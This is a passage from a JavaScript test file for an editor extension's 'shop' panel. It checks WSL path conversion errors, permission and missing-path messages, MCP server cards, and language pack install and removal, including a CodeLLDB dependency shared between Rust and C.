    process.env.WSL_DISTRO_NAME = "Ubuntu";
    fs.writeFileSync(failFile, "1");
    await openPath(failInput);
    assert.strictEqual(ui.opened.length, 0, "nothing opens when wslpath fails in WSL");
    assert.ok(
      ui.errors[0].includes(`Could not convert Windows path: ${failInput}`),
      `inside WSL error shows the input path: ${ui.errors[0]}`
    );
    assert.ok(
      !ui.errors[0].includes("only inside WSL"),
      `inside WSL error does not say only inside WSL: ${ui.errors[0]}`
    );
    fs.rmSync(failFile);
    fs.writeFileSync(outFile, "");
    await openPath(failInput);
    assert.strictEqual(ui.opened.length, 0, "nothing opens on empty wslpath output in WSL");
    assert.ok(
      ui.errors[0].includes(`Could not convert Windows path: ${failInput}`),
      `inside WSL empty output shows the input path: ${ui.errors[0]}`
    );
    assert.ok(!ui.errors[0].includes("only inside WSL"));
    fs.writeFileSync(outFile, project + "\n");
    fs.rmSync(wslpath);
    process.env.PATH = path.join(home, "no-bin");
    try {
      await openPath(failInput);
    } finally {
      process.env.PATH = savedPath;
      installWslpath();
    }
    assert.strictEqual(ui.opened.length, 0, "nothing opens when wslpath is missing in WSL");
    assert.ok(
      ui.errors[0].includes(`Could not convert Windows path: ${failInput}`),
      `inside WSL missing wslpath shows the input path: ${ui.errors[0]}`
    );
    assert.ok(!ui.errors[0].includes("only inside WSL"));
  } finally {
    process.env.PATH = savedPath;
    if (savedDistro === undefined) delete process.env.WSL_DISTRO_NAME;
    else process.env.WSL_DISTRO_NAME = savedDistro;
    fs.rmSync(failFile, { force: true });
    fs.writeFileSync(outFile, project + "\n");
    installWslpath();
  }

  // ENOENT and ENOTDIR report a missing path; other stat errors show the reason.
  const notDir = path.join(note, "child");
  await openPath(notDir);
  assert.strictEqual(ui.opened.length, 0, "nothing opens for ENOTDIR");
  assert.ok(
    ui.errors[0].includes(`Path does not exist: ${notDir}`),
    `ENOTDIR reports missing path: ${ui.errors[0]}`
  );
  const blockedDir = path.join(home, "blocked");
  const blockedChild = path.join(blockedDir, "inside");
  fs.mkdirSync(blockedDir);
  fs.writeFileSync(blockedChild, "x");
  fs.chmodSync(blockedDir, 0o000);
  try {
    await openPath(blockedChild);
  } finally {
    fs.chmodSync(blockedDir, 0o755);
  }
  assert.strictEqual(ui.opened.length, 0, "nothing opens on EACCES");
  assert.ok(
    ui.errors[0].includes(`Could not access ${blockedChild}`) &&
      /EACCES|permission denied/.test(ui.errors[0]),
    `stat error shows the reason: ${ui.errors[0]}`
  );

  // A relative path asks for a full path.
  await openPath("foo/bar");
  assert.strictEqual(ui.opened.length, 0, "nothing opens for relative path");
  assert.deepStrictEqual(readCalls(), [], "no wslpath for relative path");
  assert.match(ui.errors[0], /full path/);

  // Not full paths either: a drive without a slash and a ~user name.
  for (const form of ["C:", "~user"]) {
    await openPath(form);
    assert.strictEqual(ui.opened.length, 0, `nothing opens for ${form}`);
    assert.match(ui.errors[0], /full path/, `full path error for ${form}`);
    assert.deepStrictEqual(readCalls(), [], `no wslpath for ${form}`);
  }

  // Esc, empty input, whitespace, and quotes only do nothing and show no error.
  for (const value of [undefined, "", "   ", '""', '"   "']) {
    await openPath(value);
    assert.strictEqual(ui.errors.length, 0, `no error for ${JSON.stringify(value)}`);
    assert.strictEqual(ui.opened.length, 0, `nothing opens for ${JSON.stringify(value)}`);
    assert.deepStrictEqual(readCalls(), [], `no wslpath for ${JSON.stringify(value)}`);
  }
}

async function main() {
  require(path.join(root, "local-extension/open-codev-shop/extension.js")).activate({
    subscriptions: [],
    extensionUri: { fsPath: path.join(root, "local-extension/open-codev-shop") },
    globalStorageUri: { fsPath: path.join(home, "User", "globalStorage", "local.shop") },
    globalState: { get() {}, update: async () => {} },
    workspaceState: { get() {}, update: async () => {} },
  });
  assert.ok(provider, "provider registered");

  // No repo known: cards say so and offer no actions.
  let data = await cards();
  assert.ok(data.mcp.servers.length, "MCP catalog loaded");
  assert.ok(data.mcp.servers.every((item) => item.repo === false), "no repo, no MCP actions");

  // Repo saved by install.sh: every tab gets its actions, MCP included.
  fs.writeFileSync(path.join(home, ".config", "opencode", "open-codev.repo"), root + "\n");
  data = await cards();
  for (const item of data.mcp.servers) assert.strictEqual(item.repo, true, `mcp ${item.id}`);
  for (const item of data.skills.skills) assert.strictEqual(item.repo, true, `skill ${item.id}`);
  for (const item of data.languages.languages) assert.strictEqual(item.repo, true, `lang ${item.id}`);

  // No managed MCP: one call, no waiting.
  assert.strictEqual(mcpCalls(), 1, "nothing to wait for without managed MCPs");

  // A managed MCP on a cold service: the card waits past empty and pending.
  fs.rmSync(counter);
  fs.writeFileSync(
    path.join(home, ".config", "opencode", "mcp-managed.json"),
    JSON.stringify({ version: 1, managed: { context7: {} } })
  );
  data = await cards();
  const context7 = data.mcp.servers.find((item) => item.id === "context7");
  assert.strictEqual(context7.state, "connected", "waits for a pending MCP");
  assert.strictEqual(mcpCalls(), 3);

  // Rust and C share CodeLLDB: removing one pack keeps it for the other.
  const pack = (id) => data.languages.languages.find((item) => item.id === id);
  assert.ok(pack("rust").canCreate && !pack("markdown").canCreate);
  assert.ok(Array.isArray(pack("rust").toolsMissing));
  await provider.installLanguage("c");
  await provider.installLanguage("rust");
  data = await cards();
  assert.strictEqual(pack("rust").status, "installed");
  ui.answer = () => "Remove";
  await provider.removeLanguage("rust");
  assert.ok(installed.has("vadimcn.vscode-lldb"), "CodeLLDB kept for C");
  assert.ok(!installed.has("rust-lang.rust-analyzer"));
  assert.ok(!installed.has("tamasfe.even-better-toml"), "Python is not installed");
  await provider.removeLanguage("c");
  assert.strictEqual(installed.size, 0, "nothing left");
  ui.answer = () => undefined;

  // WSL window: the editor reads the Windows profile, not the server folder.
  const windows = path.join(home, "windows", "VSCodium", "User");
  const server = path.join(home, "User", "snippets", "markdown.json");
  fs.mkdirSync(windows, { recursive: true });
  fs.writeFileSync(
    path.join(home, ".config", "opencode", "wsl-editor.json"),
    JSON.stringify({ exe: "x", user_dir: windows })
  );
  vscode.env.remoteName = "wsl";
  await provider.installLanguage("markdown");
  assert.ok(fs.existsSync(path.join(windows, "snippets", "markdown.json")));
  assert.ok(!fs.existsSync(server), "nothing in the WSL server folder");
  data = await cards();
  assert.strictEqual(pack("markdown").status, "installed");
  ui.answer = () => "Remove";
  await provider.removeLanguage("markdown");
  ui.answer = () => undefined;
  assert.ok(!fs.existsSync(path.join(windows, "snippets", "markdown.json")));
  delete vscode.env.remoteName;

  await testMcpImport();
  await testMcpRepairAfterSetToken();
  await testMechanusModels();
  await testImports();
  testShopPackage();
  await testOpenPath();

  console.log("    shop extension cards OK");
}

main()
  .catch((error) => {
    console.error(error);
    process.exitCode = 1;
  })
  .finally(() => fs.rmSync(home, { recursive: true, force: true }));
